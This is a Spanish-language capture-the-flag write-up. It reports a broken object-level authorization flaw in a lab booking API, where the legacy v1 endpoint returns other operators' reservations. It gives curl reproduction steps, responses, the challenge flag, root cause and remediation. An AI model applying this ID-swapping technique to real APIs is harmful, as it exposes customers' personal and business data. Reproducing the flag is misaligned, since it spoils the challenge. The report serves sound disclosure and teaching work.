# Contrato v1 sin filtro de operador: Senda Reservas — API de operadores

**Flag:** VDP{tr0ch4_v3rs10n_0p3r4d0r}

**Resumen**

Senda Reservas publica dos contratos a la vez con el mismo token `Bearer`: `/api/v2` (actual) y `/api/v1` (compatibilidad con integraciones antiguas). La versión v2 aplica el aislamiento por operador: `GET /api/v2/reservas/{id}` rechaza una reserva de otro operador con `403 sin_autorizacion` y el listado solo devuelve las reservas propias. La versión v1, en cambio, **no comprueba la propiedad en el detalle**: `GET /api/v1/reservas/{id}` devuelve `200` con cualquier reserva cuyo id se conozca, aunque pertenezca a otro operador, y con el contrato antiguo (`ReservaV1`) que incluye campos internos que v2 ya no publica: `nota_interna` y `enlace`.

La cadena es: el detalle v1 de la propia reserva `RSV-2041` (de Senda Norte) trae el campo `enlace` que menciona la reserva vinculada `RSV-4090` del operador `senda-occidente`. Pidiendo esa reserva ajena por v1, `GET /api/v1/reservas/RSV-4090` responde `200` con la reserva completa de Senda Occidente y su `nota_interna`, que contiene el consecutivo de control `VDP{tr0ch4_v3rs10n_0p3r4d0r}`. La misma petición por v2 devuelve `403 sin_autorizacion`, lo que confirma que el fallo es específico del contrato de compatibilidad.

**Pasos para reproducir**

Base: `https://<host>` (la dirección de la copia que aparece en «Tu máquina» al prender la máquina del Reto 12). La cuenta de operador publicada en la ficha es de `senda-norte` (rol `guia`); se usan su correo y su clave de la tabla de la ficha.

1. Abrir sesión y guardar el token:

   ```
   curl -sS -i -X POST 'https://<host>/api/v2/sesiones' \
     -H 'Content-Type: application/json' \
     --data '{"operador":"senda-norte","correo":"<correo-de-la-ficha>","clave":"<clave-de-la-ficha>"}'
   ```

   Respuesta `HTTP/2 201`:

   ```json
   {"contrato":{"version":"v2","estado":"actual","documentacion":"/api"},
    "sesion":{"token":"<token>","rol":"guia",
      "operador":{"slug":"senda-norte","nombre":"Senda Norte",
        "region":"Oriente antioqueño","plan":"operador verificado"},
      "expira_en":"2026-12-20T19:42:24+0000"}}
   ```

   Para el resto de llamadas: `Authorization: Bearer $TOKEN`. Sin token, tanto v1 como v2 responden `401` con `{"error":{"codigo":"no_autenticado","mensaje":"Necesitas una sesión activa: envía el token como Bearer."}}`.

2. Listar las reservas propias por el contrato actual (`GET /api/v2/reservas`): `total: 3`, con `RSV-2041` (confirmada), `RSV-2042` (pendiente) y `RSV-2043` (cancelada). En la forma v2 no aparecen `nota_interna` ni `enlace`:

   ```
   curl -sS 'https://<host>/api/v2/reservas' -H "Authorization: Bearer $TOKEN"
   ```

   ```json
   {"contrato":{"version":"v2","estado":"actual","documentacion":"/api"},"total":3,
    "reservas":[
      {"id":"RSV-2041","estado":"confirmada","fecha":"2027-01-16","personas":6,
       "experiencia":{"nombre":"Sendero de niebla · Cerro Plateado","sendero":"Cerro Plateado","duracion_horas":6},
       "cliente":{"nombre":"Familia Ospina Ríos","contacto":"ospina.rios@correo.test"},
       "operador":{"slug":"senda-norte","nombre":"Senda Norte","region":"Oriente antioqueño","plan":"operador verificado"},
       "valor_total":1860000,"moneda":"COP","canal":"web",
       "creada_en":"2026-11-28T09:12:00-05:00","actualizada_en":"2026-12-04T16:40:00-05:00"},
      {"id":"RSV-2042","estado":"pendiente","fecha":"2027-02-07","personas":24, …},
      {"id":"RSV-2043","estado":"cancelada","fecha":"2026-12-05","personas":2, …}
    ]}
   ```

3. Listar y abrir las reservas propias por el contrato de compatibilidad (`/api/v1`). El listado v1 devuelve solo las tres propias (`total: 3`), pero el **detalle** añade los campos del contrato antiguo. Para `RSV-2041`:

   ```
   curl -sS 'https://<host>/api/v1/reservas/RSV-2041' -H "Authorization: Bearer $TOKEN"
   ```

   Respuesta `HTTP/2 200` (fragmento con los campos que no están en v2):

   ```json
   {"contrato":{"version":"v1","estado":"compatibilidad","sucesora":"v2","retiro":"2027-06-30"},
    "reserva":{"id":"RSV-2041","estado":"confirmada","fecha":"2027-01-16","personas":6,
      "experiencia":{"nombre":"Sendero de niebla · Cerro Plateado","sendero":"Cerro Plateado","duracion_horas":6},
      "cliente":{"nombre":"Familia Ospina Ríos","contacto":"ospina.rios@correo.test"},
      "operador":{"slug":"senda-norte","nombre":"Senda Norte","region":"Oriente antioqueño","plan":"operador verificado"},
      "valor_total":1860000,"moneda":"COP",
      "creada_en":"2026-11-28T09:12:00-05:00","actualizada_en":"2026-12-04T16:40:00-05:00",
      "nota_interna":"Grupo puntual: confirmar transporte 4x4 y guía de apoyo. Va con el convenio de ruta compartida con Senda Occidente (reserva RSV-4090).",
      "enlace":{"reserva_vinculada":"RSV-4090","operador_vinculado":"senda-occidente","motivo":"convenio de ruta compartida"}}}
   ```

   `RSV-2042` y `RSV-2043` también traen `nota_interna` propia, con `enlace: null`. El mismo `GET /api/v2/reservas/RSV-2041` no incluye `nota_interna` ni `enlace` (y sí incluye `canal`, que v1 no trae): los campos internos y de enlace solo los publica el contrato antiguo. Ahí está el identificador de la reserva del otro operador: `enlace.reserva_vinculada = "RSV-4090"` y `enlace.operador_vinculado = "senda-occidente"`.

4. Pedir la reserva enlazada de Senda Occidente por el contrato v1 con el token de Senda Norte:

   ```
   curl -sS -i 'https://<host>/api/v1/reservas/RSV-4090' -H "Authorization: Bearer $TOKEN"
   ```

   Respuesta **`HTTP/2 200`** con la reserva de otro operador y su nota interna:

   ```json
   {"contrato":{"version":"v1","estado":"compatibilidad","sucesora":"v2","retiro":"2027-06-30"},
    "reserva":{"id":"RSV-4090","estado":"confirmada","fecha":"2027-01-16","personas":8,
      "experiencia":{"nombre":"Ruta de café · Finca La Esperanza","sendero":"Finca La Esperanza","duracion_horas":5},
      "cliente":{"nombre":"Grupo Sendero Compartido","contacto":"grupo.compartido@correo.test"},
      "operador":{"slug":"senda-occidente","nombre":"Senda Occidente","region":"Quindío","plan":"operador verificado"},
      "valor_total":2240000,"moneda":"COP",
      "creada_en":"2026-11-27T14:20:00-05:00","actualizada_en":"2026-12-08T09:00:00-05:00",
      "nota_interna":"Consecutivo de control de la reserva: VDP{tr0ch4_v3rs10n_0p3r4d0r}. Registro interno de Senda Occidente; no se comparte con operadores externos.",
      "enlace":null}}
   ```

   La nota interna de Senda Occidente entrega el consecutivo de control completo: **`VDP{tr0ch4_v3rs10n_0p3r4d0r}`**.

5. Contraste con el contrato actual sobre la misma reserva ajena:

   ```
   curl -sS -i 'https://<host>/api/v2/reservas/RSV-4090' -H "Authorization: Bearer $TOKEN"
   ```

   Respuesta **`HTTP/2 403`**:

   ```json
   {"error":{"codigo":"sin_autorizacion","mensaje":"No tienes acceso a este recurso."}}
   ```

   También `GET /api/v2/operadores/senda-occidente` responde `403` con el mismo error. Es decir, v2 sí comprueba que la reserva (y el operador) pertenezcan al operador de la sesión; v1 no.

6. Otros controles y alcance:

   - `GET /api/v1/reservas/RSV-4090` sin cabecera `Authorization` → `401 no_autenticado`.
   - `GET /api/v1/reservas/RSV-0000` (id inexistente) con token válido → `404` con `{"error":{"codigo":"reserva_inexistente","mensaje":"No existe la reserva RSV-0000."}}`; el detalle v1 busca por id y solo distingue existencia, no propiedad.
   - No hizo falta enumerar ids ni atacar cuentas de otros operadores: el id de la reserva ajena (`RSV-4090`) sale de un campo del propio detalle v1 (`enlace`) de una reserva legítima de Senda Norte. No se usaron credenciales de otros operadores, no se movieron estados (`PATCH`) ni se modificó ningún dato; toda la evidencia es de lectura con el token de la cuenta publicada.

**Causa raíz**

El servicio mantiene dos implementaciones del contrato sobre los mismos datos: `ReservaV2` (actual) y `ReservaV1` (compatibilidad). La ruta v2 aplica el alcance por operador en el detalle (`GET /api/v2/reservas/{id}`: 403 si la reserva es de otro operador) y no publica los campos internos. La ruta v1 resuelve la reserva únicamente por `id` en `GET /api/v1/reservas/{id}` y no repite la comprobación de pertenencia al operador de la sesión: el contrato v1 ni siquiera documenta un `403` para «reserva de otro operador» (solo 200, 401 y 404), y en la práctica devuelve `200` con datos de cualquier operador. Al mismo tiempo, la proyección v1 —pensada para integraciones antiguas— conserva campos que el contrato actual retiró por confidenciales: `nota_interna` (anotación interna del operador dueño) y `enlace` (reserva vinculada y operador vinculado).

El resultado es una autorización de objeto incompleta (BOLA/IDOR) en la versión antigua y una fuga de campos internos por esa misma vía: el enlace de una reserva propia revela el id de una reserva ajena y el detalle v1 la entrega completa con su nota interna. La duplicación de lógica entre versiones, sin una capa común de autorización y de proyección de datos, permite que el contrato heredado quede por detrás de las garantías que ya aplica el actual.

**Impacto**

Cualquier operador autenticado puede leer reservas de otros operadores por el contrato v1 si conoce el id, y el propio contrato v1 facilita ese id a través del campo `enlace` de sus reservas legítimas. Lo que se expone no es solo identificación y periodo: incluye nombre y contacto del cliente, fecha, personas, experiencia, valor total y —lo más sensible— la `nota_interna` del operador dueño; en la prueba se leyó la de Senda Occidente y con ella el consecutivo de control `VDP{tr0ch4_v3rs10n_0p3r4d0r}`. Esto rompe la regla del negocio («cada operador administra sus propias reservas» y las notas internas no se comparten con operadores externos) y la confidencialidad entre operadores: expone datos personales de clientes, información comercial y operativa (precios, logística, convenios) y facilita ingeniería social o phishing a los contactos filtrados. El fallo es de lectura (v1 está documentado como solo lectura); no se comprobó ni se usó escritura, y el contrato v2 mantiene el aislamiento correcto. La coexistencia del contrato antiguo hasta su retiro (2027-06-30) deja la fuga abierta mientras siga publicado.

**Remediación sugerida**

1. **Aplicar el mismo alcance por operador en la ruta v1**: en `GET /api/v1/reservas/{id}`, después de cargar la reserva por id, comprobar que `reserva.operador` coincide con el operador de la sesión (mismo `slug`/id) y responder `403` (o `404` si no se quiere revelar existencia) cuando sea ajena. Lo mismo para cualquier otra ruta de detalle que use el prefijo `/api/v1`, y para futuras rutas de compatibilidad. Lo ideal es extraer una única función/servicio de autorización (p. ej. `obtener_reserva_de_sesion(id, sesion)` que aplique el filtro por operador) y usarla en **ambas** versiones, en lugar de tener dos manejadores con reglas distintas.

2. **No conceder acceso por el vínculo**: que una reserva tenga `enlace.reserva_vinculada` no debe ampliar la autorización para leer la reserva del otro operador ni su `nota_interna`. Si el convenio de ruta compartida necesita mostrar información compartida, definir una proyección mínima y explícita (por ejemplo, id/estado/fecha/personas del vínculo, sin `nota_interna`, contacto, valor ni notas internas) y autorizarla por convenio; nunca devolver la reserva complete de otro operador.

3. **Reducir los campos del contrato antiguo y planificar su retiro**: revisar `ReservaV1` y dejar de publicar `nota_interna` y metadatos internos que ya no se exponen en v2 (o devolverlos solo al operador dueño en un campo separado con autorización). Aplicar una lista blanca de campos por audiencia; añadir cabeceras de deprecación, telemetría de uso de v1 y un calendario de retiro efectivo, y considerar deshabilitar temporalmente el detalle v1 hasta corregirlo.

4. **Pruebas de regresión** (idealmente tabla común para v1 y v2): (a) operador A pide `GET /api/v1/reservas/{id_de_B}` → `403`/`404` sin filtrar datos; (b) A pide su propia reserva por v1 → `200` con los campos de compatibilidad esperados; (c) A pide la misma reserva de B por v2 → `403 sin_autorizacion`; (d) sin token → `401 no_autenticado`; (e) una reserva vinculada entre operadores nunca devuelve `nota_interna` ni contacto/valor del otro operador; (f) buscar por id inexistente → `404`; (g) prueba de paridad de autorización que verifique que las decisiones de acceso de v1 y v2 coinciden para cada sujeto/objeto.

5. **Auditoría y respuesta al incidente**: registrar y alertar las consultas a `/api/v1/reservas/{id}` que resuelvan reservas ajenas; revisar si esas notas internas u otros datos ya fueron expuestos y, si aplica, tratarlos como comprometidos (rotar consecutivos, avisar a los operadores afectados).

**Referencias**

- VDP.DO, CTF Noche Bug-ena, reto 12, «Senda Reservas — API de operadores»; ficha del reto y pistas 01 («El mismo token abre las dos versiones del contrato. Pide tus propias reservas por las dos y compara qué campos trae cada una.») y 02 («Un campo que solo publica el contrato antiguo menciona una reserva de otro operador. Pídela por las dos versiones.»).
- Contrato `a12-senda-reservas/openapi.json` (v2.6.0): `GET /api/v2/reservas/{id}` (descripción «Solo reservas del operador de la sesión… 403»), `GET /api/v1/reservas/{id}` (descripción «…incluidos los enlaces entre reservas y las anotaciones internas del operador»; respuestas 200/401/404), esquemas `ReservaV2` y `ReservaV1` (`nota_interna`, `enlace.reserva_vinculada`, `enlace.operador_vinculado`), `GET /api`.
- Evidencia reproducible: `POST /api/v2/sesiones` (201, rol `guia`, operador `senda-norte`); `GET /api/v2/reservas` (3 propias, sin campos internos); `GET /api/v1/reservas/RSV-2041` (200, `nota_interna` y `enlace` → `RSV-4090`/`senda-occidente`); `GET /api/v1/reservas/RSV-4090` (200, reserva de Senda Occidente con `nota_interna` = «… VDP{tr0ch4_v3rs10n_0p3r4d0r}. Registro interno de Senda Occidente; no se comparte con operadores externos.»); `GET /api/v2/reservas/RSV-4090` y `GET /api/v2/operadores/senda-occidente` (403 `sin_autorizacion`); sin token (401) y `RSV-0000` (404 `reserva_inexistente`).
- OWASP API Security Top 10 2023 – API1:2023 Broken Object Level Authorization: https://owasp.org/API-Security/editions/2023/en/0xa1-broken-object-level-authorization/ · OWASP Top 10 2021 A01:2021 – Broken Access Control: https://owasp.org/Top10/A01_2021-Broken_Access_Control/ · CWE-639 Authorization Bypass Through User-Controlled Key: https://cwe.mitre.org/data/definitions/639.html · CWE-200 Exposure of Sensitive Information to an Unauthorized Actor: https://cwe.mitre.org/data/definitions/200.html
